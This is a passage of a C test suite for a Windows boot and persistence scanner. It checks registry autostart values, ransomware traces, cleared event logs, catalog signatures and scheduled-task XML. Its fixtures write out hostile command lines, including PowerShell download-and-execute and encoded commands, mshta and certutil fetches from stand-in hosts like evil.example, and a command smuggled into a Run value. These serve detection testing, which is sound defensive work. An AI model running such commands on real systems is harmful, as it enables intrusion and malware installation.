/* REG_SZ of any length (hv_string takes 255 characters). */
static uint32_t long_string(hv_t *h, const char *name, const char *s) {
    static uint8_t d[8192];
    return hv_value(h, name, 1, d, hv_utf16(s, d));
}

/* Text past the 511th character counts: Userinit, Run value, IFEO Debugger and service ImagePath. */
static void test_long_values(void) {
    TEST_START("test_long_values");
    char userinit[800], run[800];
    winboot_scan_result_t *r = calloc(1, sizeof(*r));
    for (int bad = 0; bad < 2; bad++) {
        memset(userinit, ',', 600);
        memcpy(userinit, "userinit.exe", 12);
        snprintf(userinit + 600, 200, "%s", bad ? "C:\\ok\\evil.exe" : "userinit.exe");
        memset(run, ' ', 600);
        memcpy(run, "\"C:\\ok.exe\"", 11);
        snprintf(run + 600, 200, "%s", bad ? "& powershell -enc A" : "--tray");
        hv_t h;
        hv_init(&h, g_hive, sizeof(g_hive));
        uint32_t u = long_string(&h, "Userinit", userinit), v = long_string(&h, "Vendor", run);
        uint32_t wl = hv_key(&h, "Winlogon", NULL, 0, &u, 1), rk = hv_key(&h, "Run", NULL, 0, &v, 1);
        uint32_t cv[] = { hv_key(&h, "CurrentVersion", &wl, 1, NULL, 0), hv_key(&h, "CurrentVersion", &rk, 1, NULL, 0) };
        uint32_t ms_sub[] = { hv_key(&h, "Windows NT", &cv[0], 1, NULL, 0), hv_key(&h, "Windows", &cv[1], 1, NULL, 0) };
        uint32_t ms = hv_key(&h, "Microsoft", ms_sub, 2, NULL, 0);
        put("WINDOWS/system32/config/SOFTWARE", g_hive, hv_root(&h, hv_key(&h, "ROOT", &ms, 1, NULL, 0)));
        ASSERT_INT_EQ(winboot_scan_rootfs(g_root, r), BOOTLE_OK, "Scan runs");
        ASSERT_TRUE(has_rule(r, "WIN_WINLOGON_USERINIT", "") == (bad == 1), "Userinit read to its end");
        ASSERT_TRUE(has_rule(r, "WIN_RUN_KEY", "Vendor") == (bad == 1), "Run value read to its end");
    }
    free(r);
    TEST_PASS("test_long_values");
}

/* SYSTEM hive with one demand-start service, and extra as a boot-start one when set. */
static size_t system_hive(const char *extra) {
    hv_t h;
    hv_init(&h, g_hive, sizeof(g_hive));
    uint32_t three = hv_dword(&h, "Start", 3), zero = hv_dword(&h, "Start", 0);
    uint32_t svc[] = { hv_key(&h, "null", NULL, 0, &three, 1), hv_key(&h, extra ? extra : "x", NULL, 0, &zero, 1) };
    uint32_t svcs = hv_key(&h, "Services", svc, extra ? 2 : 1, NULL, 0), cur = hv_dword(&h, "Current", 1);
    uint32_t top[] = { hv_key(&h, "Select", NULL, 0, &cur, 1), hv_key(&h, "ControlSet001", &svcs, 1, NULL, 0) };
    return hv_root(&h, hv_key(&h, "ROOT", top, 2, NULL, 0));
}

/* A hive that is missing or damaged, and a driver whose name is long, never pass as checked. */
static void test_not_checked(void) {
    TEST_START("test_not_checked");
    char saved[sizeof(g_root)], cmd[600], rel[400], name[252];
    memcpy(saved, g_root, sizeof(g_root));
    snprintf(g_root, sizeof(g_root), "%s", "/tmp/test_bootle_wnc_XXXXXX");
    ASSERT_TRUE(mkdtemp(g_root) != NULL, "Second root created");
    static const char *const dirs[] = { "Windows", "Windows/System32", "Windows/System32/config",
                                        "Windows/System32/drivers", "Users", "Users/bob", "Users/Public" };
    for (size_t i = 0; i < sizeof(dirs) / sizeof(dirs[0]); i++) mk(dirs[i]);
    winboot_scan_result_t *r = calloc(1, sizeof(*r));
    ASSERT_INT_EQ(winboot_scan_rootfs(g_root, r), BOOTLE_OK, "Scan runs");
    ASSERT_INT_EQ(r->not_checked, 2, "Missing SYSTEM and SOFTWARE hives counted");
    put("Windows/System32/config/SYSTEM", g_hive, system_hive(NULL));
    size_t len = software_hive(false);
    put("Windows/System32/config/SOFTWARE", g_hive, len);
    put("Users/bob/NTUSER.DAT", g_hive, len);
    ASSERT_INT_EQ(winboot_scan_rootfs(g_root, r), BOOTLE_OK, "Scan runs");
    ASSERT_INT_EQ(r->not_checked, 0, "Good hives; Users/Public has no NTUSER.DAT");
    put("Users/bob/NTUSER.DAT", (const uint8_t *)"not a hive", 10);
    ASSERT_INT_EQ(winboot_scan_rootfs(g_root, r), BOOTLE_OK, "Scan runs");
    ASSERT_INT_EQ(r->not_checked, 1, "Damaged NTUSER.DAT counted");
    put("Users/bob/NTUSER.DAT", g_hive, len);

    uint8_t b[0x400];
    memset(name, 'a', sizeof(name) - 1);
    name[251] = '\0';
    snprintf(rel, sizeof(rel), "Windows/System32/drivers/%s.sys", name);  // NAME_MAX, 255 bytes
    for (int bad = 0; bad < 2; bad++) {
        put(rel, b, build_pe(b, sizeof(b), bad == 1));
        ASSERT_INT_EQ(winboot_scan_rootfs(g_root, r), BOOTLE_OK, "Scan runs");
        ASSERT_INT_EQ(r->files_checked, 1, "Driver with a 255-byte name checked");
        ASSERT_TRUE(has_finding(r, "aaa", "does not verify") == (bad == 1), "Only the broken signature is a finding");
        ASSERT_INT_EQ(r->not_checked, 0, "Nothing skipped");
    }
    put("Windows/System32/config/SYSTEM", g_hive, system_hive(name));
    ASSERT_INT_EQ(winboot_scan_rootfs(g_root, r), BOOTLE_OK, "Scan runs");
    ASSERT_INT_EQ(r->not_checked, 0, "Boot-start service with a long name finds its driver");
    put("Windows/System32/config/SYSTEM", g_hive, system_hive("gone"));
    ASSERT_INT_EQ(winboot_scan_rootfs(g_root, r), BOOTLE_OK, "Scan runs");
    ASSERT_INT_EQ(r->not_checked, 1, "Boot-start service without a file counted");
    free(r);
    snprintf(cmd, sizeof(cmd), "rm -rf '%s'", g_root);
    if (system(cmd) != 0) fprintf(stderr, "warning: cleanup of %s failed\n", g_root);
    memcpy(g_root, saved, sizeof(g_root));
    TEST_PASS("test_not_checked");
}

/* A root without System32/drivers still gets the persistence checks. */
static void test_no_drivers_dir(void) {
    TEST_START("test_no_drivers_dir");
    char saved[sizeof(g_root)];
    memcpy(saved, g_root, sizeof(g_root));
    snprintf(g_root, sizeof(g_root), "%s", "/tmp/test_bootle_wnd_XXXXXX");
    ASSERT_TRUE(mkdtemp(g_root) != NULL, "Second root created");
    mk("Windows");
    mk("Windows/System32");
    mk("Windows/System32/config");
    uint8_t b[0x400];
    size_t len = build_pe(b, sizeof(b), false);
    put("Windows/System32/ntoskrnl.exe", b, len);
    put("Windows/System32/config/SOFTWARE", g_hive, software_hive(true));
    winboot_scan_result_t *r = calloc(1, sizeof(*r));
    ASSERT_INT_EQ(winboot_scan_rootfs(g_root, r), BOOTLE_OK, "Scan runs");
    ASSERT_TRUE(has_rule(r, "WIN_WINLOGON_SHELL", ""), "SOFTWARE hive checked without a drivers dir");
    free(r);
    char cmd[128];
    snprintf(cmd, sizeof(cmd), "rm -rf '%s'", g_root);
    if (system(cmd) != 0) fprintf(stderr, "warning: cleanup of %s failed\n", g_root);
    memcpy(g_root, saved, sizeof(g_root));
    TEST_PASS("test_no_drivers_dir");
}

static void test_ransomware(void) {
    TEST_START("test_ransomware");
    mk("Users");
    mk("Users/alice");
    mk("Users/alice/Documents");
    char rel[128];
    winboot_scan_result_t *r = calloc(1, sizeof(*r));
    for (int n = 9; n <= 10; n++) {
        snprintf(rel, sizeof(rel), "Users/alice/Documents/report%d.docx.lockbit", n);
        put(rel, (const uint8_t *)"x", 1);
        if (n == 9)
            for (int i = 0; i < 8; i++) {
                snprintf(rel, sizeof(rel), "Users/alice/Documents/report%d.docx.lockbit", i);
                put(rel, (const uint8_t *)"x", 1);
                snprintf(rel, sizeof(rel), "Users/alice/Documents/photo%d.jpg.bak", i);  // a backup tool's copies
                put(rel, (const uint8_t *)"x", 1);
            }
        ASSERT_INT_EQ(winboot_scan_rootfs(g_root, r), BOOTLE_OK, "Scan runs");
        ASSERT_TRUE(has_rule(r, "WIN_RANSOM_ENCRYPTED", "lockbit") == (n == 10), "Ten renamed documents, not nine");
    }
    ASSERT_TRUE(!has_rule(r, "WIN_RANSOM_ENCRYPTED", ".bak"), "Backup copies are not ransomware");
    static const char note[] = "Your files are encrypted. Visit http://abc.onion to restore them.";
    mk("Users/alice/Desktop");
    put("Users/alice/Desktop/HOW_TO_DECRYPT.txt", (const uint8_t *)note, sizeof(note));
    put("Users/alice/Desktop/readme.txt", (const uint8_t *)"Install notes", 13);
    ASSERT_INT_EQ(winboot_scan_rootfs(g_root, r), BOOTLE_OK, "Scan runs");
    ASSERT_TRUE(has_rule(r, "WIN_RANSOM_NOTE", "HOW_TO_DECRYPT"), "Note naming an .onion site flagged");
    ASSERT_TRUE(!has_rule(r, "WIN_RANSOM_NOTE", "readme"), "Plain readme not flagged");
    put("Users/alice/Desktop/RESTORE_FILES.txt", (const uint8_t *)"pay at abc.onion", 16);  // .onion is the last 6 bytes
    put("Users/alice/Desktop/recover_notes.txt", (const uint8_t *)"see abc.onio", 12);
    ASSERT_INT_EQ(winboot_scan_rootfs(g_root, r), BOOTLE_OK, "Scan runs");
    ASSERT_TRUE(has_rule(r, "WIN_RANSOM_NOTE", "RESTORE_FILES"), "Note ending in .onion flagged");
    ASSERT_TRUE(!has_rule(r, "WIN_RANSOM_NOTE", "recover_notes"), "Note without .onion not flagged");
    mk("Users/bob");
    mk("Users/bob/Pictures");
    static const struct { const char *inner, *ext; bool bad; } sets[] = {
        { "jpg", "xmp", false }, { "jpg", "json", false }, { "mp4", "srt", false }, { "pdf", "p7s", false },
        { "png", "import", false }, { "pdf", "zst", false }, { "docx", "locked", true }, { "pdf", "enc", true },
    };
    for (size_t k = 0; k < sizeof(sets) / sizeof(sets[0]); k++)
        for (int i = 0; i < 10; i++) {
            snprintf(rel, sizeof(rel), "Users/bob/Pictures/file%d.%s.%s", i, sets[k].inner, sets[k].ext);
            put(rel, (const uint8_t *)"x", 1);
        }
    memset(r, 0, sizeof(*r));
    ASSERT_INT_EQ(winboot_scan_rootfs(g_root, r), BOOTLE_OK, "Scan runs");
    for (size_t k = 0; k < sizeof(sets) / sizeof(sets[0]); k++) {
        char want[32];
        snprintf(want, sizeof(want), ".%s, as", sets[k].ext);
        ASSERT_TRUE(has_rule(r, "WIN_RANSOM_ENCRYPTED", want) == sets[k].bad, sets[k].ext);
    }
    char cmd[128];
    snprintf(cmd, sizeof(cmd), "rm -rf '%s/Users/bob'", g_root);
    ASSERT_TRUE(system(cmd) == 0, "Users/bob removed");
    free(r);
    TEST_PASS("test_ransomware");
}

/* EVTX file: header plus one chunk with record ids 1..n; with_clear embeds the LogFileCleared element name. */
static size_t build_evtx(uint8_t *b, uint64_t n, bool with_clear) {
    memset(b, 0, 4096 + 65536);
    memcpy(b, "ElfFile", 8);
    uint8_t *c = b + 4096;
    memcpy(c, "ElfChnk", 8);
    uint64_t first = 1;
    memcpy(c + 24, &first, 8);
    memcpy(c + 32, &n, 8);
    uint32_t free_off = 4096;
    memcpy(c + 48, &free_off, 4);
    memcpy(c + 512, "**\0\0", 4);
    if (with_clear) {
        static const char name[] = "LogFileCleared";
        for (size_t i = 0; i < sizeof(name) - 1; i++) c[700 + 2 * i] = (uint8_t)name[i];
    }
    return 4096 + 65536;
}

static void test_evtx(void) {
    TEST_START("test_evtx");
    uint8_t *b = calloc(1, 4096 + 65536);
    uint64_t n = 0;
    size_t len = build_evtx(b, 40, false);
    ASSERT_INT_EQ(winboot_evtx_scan(b, len, &n), 0, "Normal log has no clear event");
    ASSERT_TRUE(n == 40, "Records counted from the chunk header");
    ASSERT_INT_EQ(winboot_evtx_scan(b, 100, &n), -1, "Truncated file is not EVTX");
    uint64_t lo = 0, hi = UINT64_MAX;
    memcpy(b + 4096 + 24, &lo, 8);
    memcpy(b + 4096 + 32, &hi, 8);
    ASSERT_INT_EQ(winboot_evtx_scan(b, len, &n), 0, "Full-range chunk parses");
    ASSERT_TRUE(n == UINT64_MAX, "Record count saturates instead of wrapping to zero");
    len = build_evtx(b, 40, true);
    ASSERT_INT_EQ(winboot_evtx_scan(b, len, &n), 1, "Clear event before FreeSpaceOffset counts");
    uint32_t free_off = 700;
    memcpy(b + 4096 + 48, &free_off, 4);
    ASSERT_INT_EQ(winboot_evtx_scan(b, len, &n), 0, "Stale clear event in the slack past FreeSpaceOffset ignored");
    free_off = 65537;
    memcpy(b + 4096 + 48, &free_off, 4);
    ASSERT_INT_EQ(winboot_evtx_scan(b, len, &n), 0, "FreeSpaceOffset past the chunk is rejected");
    ASSERT_TRUE(n == 0, "Chunk with a bad FreeSpaceOffset is skipped");
    len = build_evtx(b, 40, false);

    winboot_scan_result_t *r = calloc(1, sizeof(*r));
    mk("WINDOWS/system32/winevt");
    mk("WINDOWS/system32/winevt/Logs");
    put("WINDOWS/system32/winevt/Logs/Security.evtx", b, len);
    put("WINDOWS/system32/winevt/Logs/System.evtx", b, len);
    ASSERT_INT_EQ(winboot_scan_rootfs(g_root, r), BOOTLE_OK, "Scan runs");
    ASSERT_TRUE(!has_rule(r, "WIN_EVTX_LOG_CLEARED", "") && !has_rule(r, "WIN_EVTX_LOG_MISSING", ""),
                "Intact logs are not flagged");

    len = build_evtx(b, 1, true);
    put("WINDOWS/system32/winevt/Logs/Security.evtx", b, len);
    ASSERT_INT_EQ(winboot_scan_rootfs(g_root, r), BOOTLE_OK, "Scan runs");
    ASSERT_TRUE(has_rule(r, "WIN_EVTX_LOG_CLEARED", "1102"), "Security log clear flagged");
    ASSERT_TRUE(!has_rule(r, "WIN_EVTX_LOG_CLEARED", "104"), "System log left alone");

    /* A healthy Security.evtx over 256 MiB streams cleanly; a clear event in its last chunk is still found. */
    char p[600];
    snprintf(p, sizeof(p), "%s/WINDOWS/system32/winevt/Logs/Security.evtx", g_root);
    for (int clear = 0; clear < 2; clear++) {
        len = build_evtx(b, 40, clear != 0);
        int fd = open(p, O_WRONLY | O_CREAT | O_TRUNC, 0644);
        ASSERT_TRUE(fd >= 0, "Large Security.evtx created");
        off_t last = 4096 + (off_t)4097 * 65536;  // past the old 256 MiB read cap; the chunks before it are sparse zeros
        ASSERT_TRUE(pwrite(fd, b, 4096, 0) == 4096 && pwrite(fd, b + 4096, 65536, last) == 65536, "Large log written");
        close(fd);
        ASSERT_INT_EQ(winboot_scan_rootfs(g_root, r), BOOTLE_OK, "Scan runs");
        ASSERT_TRUE(!has_rule(r, "WIN_EVTX_LOG_MISSING", ""), "Large healthy log is not reported missing");
        ASSERT_TRUE(has_rule(r, "WIN_EVTX_LOG_CLEARED", "1102") == (clear == 1), "Clear event past 256 MiB found");
    }
    unlink(p);
    ASSERT_INT_EQ(winboot_scan_rootfs(g_root, r), BOOTLE_OK, "Scan runs");
    ASSERT_TRUE(has_rule(r, "WIN_EVTX_LOG_MISSING", "missing"), "Deleted Security log flagged");
    snprintf(p, sizeof(p), "%s/WINDOWS/system32/winevt/Logs/System.evtx", g_root);
    unlink(p);
    snprintf(p, sizeof(p), "%s/WINDOWS/system32/winevt/Logs", g_root);
    rmdir(p);
    free(r);
    free(b);
    TEST_PASS("test_evtx");
}

static void hex32(const char *hex, uint8_t out[32]) {
    for (int i = 0; i < 32; i++) {
        unsigned v = 0;
        sscanf(hex + i * 2, "%2x", &v);
        out[i] = (uint8_t)v;
    }
}

static size_t find(const uint8_t *hay, size_t n, const uint8_t *needle, size_t k) {
    for (size_t i = 0; i + k <= n; i++)
        if (memcmp(hay + i, needle, k) == 0) return i;
    return n;
}

#define CATDIR "WINDOWS/system32/catroot/{f750e6c3-38ee-11d1-85e5-00c04fc295ee}"

/* An unsigned file whose Authenticode hash a trusted catalog lists is catalog-signed; a catalog that is tampered,
 * truncated or signed by someone else vouches for nothing, and a file changed after cataloging is still unsigned. */
static void test_catalog(void) {
    TEST_START("test_catalog");
    uint8_t drv[0x400], core[0x400], hash[32], core_hash[32], got[4][32];
    static uint8_t cat[4096], bad[4096];
    size_t dlen = build_pe(drv, sizeof(drv), false);
    drv[0x250] ^= 0x5A;  // not the same bytes as plain.sys
    size_t clen_core = build_pe(core, sizeof(core), false);
    core[0x260] ^= 0x33;
    pe_efi_info_t pe;
    ASSERT_INT_EQ(uefi_parse_pe_buffer(drv, dlen, &pe), BOOTLE_OK, "Driver parses");
    hex32(pe.authenticode_sha256, hash);
    ASSERT_INT_EQ(uefi_parse_pe_buffer(core, clen_core, &pe), BOOTLE_OK, "Core file parses");
    hex32(pe.authenticode_sha256, core_hash);

    EVP_PKEY *key = EVP_RSA_gen(2048), *other = EVP_RSA_gen(2048);
    X509 *cert = fixture_cert(key), *other_cert = fixture_cert(other);
    unsigned char *ca = NULL, *other_ca = NULL;
    int ca_len = i2d_X509(cert, &ca), other_len = i2d_X509(other_cert, &other_ca);
    size_t clen = fixture_catalog(cat, sizeof(cat), key, cert, hash);
    ASSERT_TRUE(clen > 0 && ca_len > 0 && other_len > 0, "Catalog built");

    ASSERT_INT_EQ(authenticode_catalog_hashes(cat, clen, ca, (size_t)ca_len, got, 4), 1, "Trusted catalog lists one hash");
    ASSERT_TRUE(memcmp(got[0], hash, 32) == 0, "It is the driver's hash");
    ASSERT_INT_EQ(authenticode_catalog_hashes(cat, clen, ca, (size_t)ca_len, got, 0), 0, "max bounds the output");
    ASSERT_INT_EQ(authenticode_catalog_hashes(cat, clen, NULL, 0, got, 4), -1, "Test-signed catalog is not Microsoft's");
    ASSERT_INT_EQ(authenticode_catalog_hashes(cat, clen, other_ca, (size_t)other_len, got, 4), -1, "Other CA rejected");
    bool truncated_ok = true;
    for (size_t cut = 0; cut < clen; cut += 7)
        truncated_ok &= authenticode_catalog_hashes(cat, cut, ca, (size_t)ca_len, got, 4) == -1;
    ASSERT_TRUE(truncated_ok, "Every truncated catalog is rejected");
    memcpy(bad, cat, clen);
    size_t at = find(bad, clen, hash, 32);
    ASSERT_TRUE(at < clen, "Hash found in the catalog");
    bad[at] ^= 1;  // an attacker swaps in the hash of their driver
    ASSERT_INT_EQ(authenticode_catalog_hashes(bad, clen, ca, (size_t)ca_len, got, 4), -1, "Changed member list rejected");
    memcpy(bad, cat, clen);
    bad[clen - 1] ^= 1;  // last byte of the signature
    ASSERT_INT_EQ(authenticode_catalog_hashes(bad, clen, ca, (size_t)ca_len, got, 4), -1, "Broken signature rejected");

    put("WINDOWS/system32/Drivers/catdrv.sys", drv, dlen);
    put("WINDOWS/system32/winload.efi", core, clen_core);
    winboot_scan_result_t *r = calloc(1, sizeof(*r));
    ASSERT_INT_EQ(winboot_scan_rootfs(g_root, r), BOOTLE_OK, "Scan runs");
    int unsigned0 = r->drivers_unsigned;
    ASSERT_INT_EQ(r->catalog_signed, 0, "No catalogs, nothing catalog-signed");
    ASSERT_TRUE(has_finding(r, "winload.efi", "no embedded signature"), "Uncataloged unsigned core file flagged");

    mk("WINDOWS/system32/catroot");
    mk(CATDIR);
    put(CATDIR "/drv.cat", cat, clen);
    put(CATDIR "/core.cat", cat, fixture_catalog(cat, sizeof(cat), key, cert, core_hash));
    put(CATDIR "/broken.cat", bad, clen);
    put(CATDIR "/short.cat", bad, 40);
    ASSERT_INT_EQ(winboot_scan_rootfs(g_root, r), BOOTLE_OK, "Scan runs");
    ASSERT_INT_EQ(r->catalog_signed, 0, "Microsoft roots reject test-signed catalogs");
    ASSERT_INT_EQ(r->drivers_unsigned, unsigned0, "Driver still counted unsigned");

    winboot_set_catalog_ca(ca, (size_t)ca_len);
    ASSERT_INT_EQ(winboot_scan_rootfs(g_root, r), BOOTLE_OK, "Scan runs");
    ASSERT_INT_EQ(r->catalog_signed, 2, "Cataloged driver and core file are catalog-signed");
    ASSERT_INT_EQ(r->drivers_unsigned, unsigned0 - 1, "Cataloged driver is not counted unsigned");
    ASSERT_TRUE(!has_finding(r, "winload.efi", ""), "Cataloged core file is not a finding");

    drv[0x251] ^= 1;
    core[0x261] ^= 1;
    put("WINDOWS/system32/Drivers/catdrv.sys", drv, dlen);
    put("WINDOWS/system32/winload.efi", core, clen_core);
    ASSERT_INT_EQ(winboot_scan_rootfs(g_root, r), BOOTLE_OK, "Scan runs");
    ASSERT_INT_EQ(r->catalog_signed, 0, "Changed files no longer match the catalog");
    ASSERT_INT_EQ(r->drivers_unsigned, unsigned0, "Changed driver counted unsigned");
    ASSERT_TRUE(has_finding(r, "winload.efi", "no embedded signature"), "Changed core file flagged");

    winboot_set_catalog_ca(NULL, 0);
    char p[600];
    static const char *const rm[] = { "Drivers/catdrv.sys", "winload.efi", "catroot/{f750e6c3-38ee-11d1-85e5-00c04fc295ee}/drv.cat",
                                      "catroot/{f750e6c3-38ee-11d1-85e5-00c04fc295ee}/core.cat",
                                      "catroot/{f750e6c3-38ee-11d1-85e5-00c04fc295ee}/broken.cat",
                                      "catroot/{f750e6c3-38ee-11d1-85e5-00c04fc295ee}/short.cat" };
    for (size_t i = 0; i < sizeof(rm) / sizeof(rm[0]); i++) {
        snprintf(p, sizeof(p), "%s/WINDOWS/system32/%s", g_root, rm[i]);
        unlink(p);
    }
    free(r);
    OPENSSL_free(ca);
    OPENSSL_free(other_ca);
    X509_free(cert);
    X509_free(other_cert);
    EVP_PKEY_free(key);
    EVP_PKEY_free(other);
    TEST_PASS("test_catalog");
}

/* Task Scheduler XML in UTF-16LE, as Windows writes it: BOM (optional), then every ASCII char followed by a NUL. */
static size_t utf16le(const char *s, bool bom, uint8_t *out, size_t cap) {
    size_t n = 0;
    if (bom && cap >= 2) {
        out[n++] = 0xFF;
        out[n++] = 0xFE;
    }
    for (; *s && n + 2 <= cap; s++) {
        out[n++] = (uint8_t)*s;
        out[n++] = 0;
    }
    return n;
}

static const char *task_xml(const char *cmd, const char *args, char *out, size_t n) {
    snprintf(out, n,
             "<?xml version=\"1.0\" encoding=\"UTF-16\"?>\n<Task version=\"1.2\" "
             "xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\">\n  <Actions Context=\"Author\">\n"
             "    <Exec>\n      <Command>%s</Command>\n%s%s%s    </Exec>\n  </Actions>\n</Task>\n",
             cmd, args ? "      <Arguments>" : "", args ? args : "", args ? "</Arguments>\n" : "");
    return out;
}

static void test_sched_tasks(void) {
    TEST_START("test_sched_tasks");
    static const struct { const char *cmd, *args; bool bad; } cases[] = {
        { "%windir%\\system32\\defrag.exe", "-c -h -o -$", false },
        { "C:\\Windows\\System32\\sc.exe", "start wuauserv", false },
        { "%systemroot%\\system32\\usoclient.exe", "StartScan", false },
        { "C:\\Program Files\\Google\\Update\\GoogleUpdate.exe", "/ua /installsource scheduler", false },
        { "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.24090.11-0\\MpCmdRun.exe",
          "Scan -ScheduleJob -ScanTrigger 55", false },
        { "%localappdata%\\Microsoft\\OneDrive\\OneDriveStandaloneUpdater.exe", "/reporting", false },
        { "powershell.exe", "-NoProfile -ExecutionPolicy Bypass -File \"C:\\Program Files\\Vendor\\job.ps1\"", false },
        { "powershell.exe", "-NoP -W Hidden -EncodedCommand SQBFAFgA", true },
        { "powershell", "-c \"IEX (New-Object Net.WebClient).DownloadString('http://x/a')\"", true },
        { "mshta.exe", "https://evil.example/p.hta", true },
        { "C:\\Windows\\System32\\certutil.exe", "-urlcache -f http://x/a.exe C:\\Users\\Public\\a.exe", true },
        { "rundll32.exe", "C:\\ProgramData\\x\\y.dll,Start", true },
        { "C:\\Users\\bob\\AppData\\Roaming\\svc\\svc.exe", NULL, true },
        { "C:\\Windows\\Temp\\upd.exe", NULL, true },
    };
    char xml[1024], cmd[256];
    uint8_t wide[2048];
    for (size_t i = 0; i < sizeof(cases) / sizeof(cases[0]); i++) {
        task_xml(cases[i].cmd, cases[i].args, xml, sizeof(xml));
        ASSERT_TRUE((winboot_inspect_task_xml((const uint8_t *)xml, strlen(xml), cmd, sizeof(cmd)) != NULL) == cases[i].bad,
                    cases[i].cmd);
        for (int bom = 0; bom < 2; bom++) {
            size_t n = utf16le(xml, bom == 1, wide, sizeof(wide));
            ASSERT_TRUE((winboot_inspect_task_xml(wide, n, cmd, sizeof(cmd)) != NULL) == cases[i].bad, cases[i].cmd);
        }
    }
    task_xml("mshta.exe", "https://evil.example/p.hta", xml, sizeof(xml));
    ASSERT_TRUE(winboot_inspect_task_xml((const uint8_t *)xml, strlen(xml), cmd, sizeof(cmd)) != NULL, "mshta");
    ASSERT_TRUE(strstr(cmd, "mshta.exe https://evil.example") != NULL, "cmdline holds Command and Arguments");
    const char *upper = "<TASK><ACTIONS><EXEC><COMMAND>C:\\Users\\Public\\x.exe</COMMAND></EXEC></ACTIONS></TASK>";
    ASSERT_TRUE(winboot_inspect_task_xml((const uint8_t *)upper, strlen(upper), NULL, 0) != NULL, "tags match any case");
    const char *outside = "<Task><Command>C:\\Users\\Public\\x.exe</Command><Exec></Exec></Task>";
    ASSERT_TRUE(winboot_inspect_task_xml((const uint8_t *)outside, strlen(outside), NULL, 0) == NULL,
                "a Command outside <Exec> is no action");

    /* End to end: System32/Tasks walked case-insensitively, a benign Microsoft task and a UTF-16LE dropper. */
    mk("WINDOWS/system32/Tasks");
    mk("WINDOWS/system32/Tasks/Microsoft");
    mk("WINDOWS/system32/Tasks/Microsoft/Windows");
    mk("WINDOWS/system32/Tasks/Microsoft/Windows/Defrag");
    task_xml("%windir%\\system32\\defrag.exe", "-c -h -o -$", xml, sizeof(xml));
    put("WINDOWS/system32/Tasks/Microsoft/Windows/Defrag/ScheduledDefrag", wide, utf16le(xml, true, wide, sizeof(wide)));
    task_xml("powershell.exe", "-w hidden -enc SQBFAFgA", xml, sizeof(xml));
    put("WINDOWS/system32/Tasks/OneDrive Updater", wide, utf16le(xml, true, wide, sizeof(wide)));
    winboot_scan_result_t *r = calloc(1, sizeof(*r));
    ASSERT_TRUE(r != NULL, "alloc");
    ASSERT_INT_EQ(winboot_scan_rootfs(g_root, r), BOOTLE_OK, "Scan runs");
    ASSERT_TRUE(has_finding(r, "OneDrive Updater", ""), "UTF-16LE dropper task reported");
    ASSERT_TRUE(!has_finding(r, "ScheduledDefrag", ""), "stock defrag task is clean");
    int high = 0;
    for (int i = 0; i < r->threats_detected; i++)
        high += strcmp(r->findings[i].rule_id, "WIN_SCHED_TASK_SUSPICIOUS") == 0 && r->findings[i].severity == SEVERITY_HIGH;
    ASSERT_INT_EQ(high, 1, "one HIGH task finding");
    free(r);
    char rm[600];
    snprintf(rm, sizeof(rm), "rm -rf '%s/WINDOWS/system32/Tasks'", g_root);
    ASSERT_TRUE(system(rm) == 0, "cleanup");
    TEST_PASS("test_sched_tasks");
}

/* How each action is graded, whatever way the XML spells it. */
static void test_task_actions(void) {
    TEST_START("test_task_actions");
    static const char P[] = "powershell.exe";
    static const struct { const char *cmd, *args; bootle_severity_t sev; } cases[] = {
        { P, "-nop -e AAAA", SEVERITY_HIGH },
        { P, "-enco AAAA", SEVERITY_HIGH },
        { P, "/e AAAA", SEVERITY_HIGH },
        { P, "-wi hidden -file c:\\x.ps1", SEVERITY_HIGH },
        { P, "-windowsty 1 c:\\x.ps1", SEVERITY_HIGH },
        { "cmd.exe", "/c start powershell -e AAAA", SEVERITY_HIGH },
        { P, "-w normal -ErrorAction Stop -ex Bypass -Command Get-Date", SEVERITY_INFO },
        { P, "-File \"C:\\Program Files\\Vendor\\job.ps1\" -e prod", SEVERITY_INFO },
        { P, "-File C:\\Users\\Public\\a.ps1", SEVERITY_HIGH },
        { P, "-File C:\\ProgramData\\Vendor\\a.ps1", SEVERITY_MEDIUM },
        { "wscript.exe", "C:\\Users\\Public\\a.vbs", SEVERITY_HIGH },
        { "C:\\Windows\\System32\\cscript.exe", "//B C:/Windows/Temp/a.vbs", SEVERITY_HIGH },
        { "cscript.exe", "//B \"C:\\Program Files\\Vendor\\a.vbs\"", SEVERITY_INFO },
        { "cmd.exe", "/c C:\\Users\\Public\\a.exe", SEVERITY_HIGH },
        { "cmd.exe", "/c \"C:\\Program Files\\Vendor\\a.bat\"", SEVERITY_INFO },
        { "%LOCALAPPDATA%\\evil.exe", "", SEVERITY_MEDIUM },
        { "%LOCALAPPDATA%\\Microsoft\\OneDrive\\..\\..\\evil.exe", "", SEVERITY_MEDIUM },
        { "C:/Users/Public/evil.exe", "", SEVERITY_HIGH },
        { "C:\\\\Users\\\\Public\\\\evil.exe", "", SEVERITY_HIGH },
        { "C:\\Users\\bob\\AppData\\Local\\Programs\\Opera\\autoupdate\\opera_autoupdate.exe", "--scheduledtask", SEVERITY_MEDIUM },
        { "C:\\Users\\bob\\AppData\\Local\\Temp\\a.exe", "", SEVERITY_HIGH },
        { "C:\\ProgramData\\x\\a.exe", "\\ProgramData\\Microsoft\\Windows Defender\\", SEVERITY_MEDIUM },
    };
    char xml[4096], cmd[256];
    bootle_severity_t sev;
    bool part;
    for (size_t i = 0; i < sizeof(cases) / sizeof(cases[0]); i++) {
        task_xml(cases[i].cmd, cases[i].args, xml, sizeof(xml));
        const char *why = winboot_inspect_task((const uint8_t *)xml, strlen(xml), cmd, sizeof(cmd), &sev, &part);
        ASSERT_INT_EQ(sev, cases[i].sev, cases[i].args[0] ? cases[i].args : cases[i].cmd);
        ASSERT_TRUE((why != NULL) == (sev != SEVERITY_INFO) && !part, "Reason and severity agree");
    }
    char pad[700];
    for (int bad = 0; bad < 2; bad++) {
        memset(pad, ' ', 600);
        memcpy(pad, "-NoProfile", 10);
        snprintf(pad + 600, 100, "%s", bad ? "-enc AAAA" : "-Command Get-Date");
        task_xml(P, pad, xml, sizeof(xml));
        ASSERT_TRUE((winboot_inspect_task_xml((const uint8_t *)xml, strlen(xml), NULL, 0) != NULL) == (bad == 1),
                    "Arguments read past 511 characters");
    }

    #define EXEC(c, a) "<Task><Actions><Exec><Command>" c "</Command><Arguments>" a "</Arguments></Exec></Actions></Task>"
    static const struct { const char *xml; bootle_severity_t sev; bool part; } docs[] = {
        { EXEC("power&#115;hell&#x2E;exe", "-enc AAAA"), SEVERITY_HIGH, false },
